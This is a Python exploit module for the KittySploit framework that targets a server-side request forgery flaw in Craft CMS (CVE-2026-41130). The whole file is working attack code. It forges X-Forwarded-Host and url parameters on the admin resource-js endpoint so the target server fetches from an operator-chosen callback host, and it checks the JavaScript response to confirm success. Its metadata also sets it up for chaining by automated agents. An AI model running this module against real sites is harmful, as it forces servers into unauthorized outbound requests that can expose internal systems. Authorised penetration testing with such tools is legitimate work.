#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-41130 — Craft CMS app/resource-js SSRF via X-Forwarded-Host."""

from __future__ import annotations

import secrets
from urllib.parse import quote

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Craft CMS CVE-2026-41130 resource-js SSRF",
        "description": (
            "Fetches attacker-controlled URL through resource-js using "
            "X-Forwarded-Host as asset base (provide ssrf_host callback)."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-41130"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-41130"],
        "tags": ["craftcms", "ssrf", "cve-2026-41130", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["ssrf_proof"],
            "chain": {
                "suggested_followups": ["scanner/http/craftcms_cve_2026_41130_detect"],
            },
        },
    }

    ssrf_host = OptString(
        "",
        "Callback host that receives the outbound fetch (Interactsh/Burp)",
        required=True,
    )
    scheme = OptString("http", "Scheme for forged asset URL", required=False)

    def run(self):
        host = str(self.ssrf_host or "").strip()
        if not host:
            print_error("ssrf_host is required")
            return False
        proto = str(self.scheme or "http").strip().rstrip(":")
        token = secrets.token_hex(4)
        asset = f"{proto}://{host}/cpresources/{token}.js"
        path = (
            "/index.php?p=admin/actions/app/resource-js"
            f"&url={quote(asset, safe='')}"
        )
        r = self.http_request(
            "GET",
            path,
            headers={
                "X-Forwarded-Host": host,
                "X-Forwarded-Proto": proto,
            },
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("resource-js did not return 200")
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "javascript" not in ct:
            print_error("Response is not application/javascript")
            return False
        print_success("Craft resource-js SSRF returned JS proxy response")
        print_status((r.text or "")[:400])
        self.set_info(
            severity="medium",
            cve="CVE-2026-41130",
            ssrf_host=host,
            asset_url=asset,
        )
        return True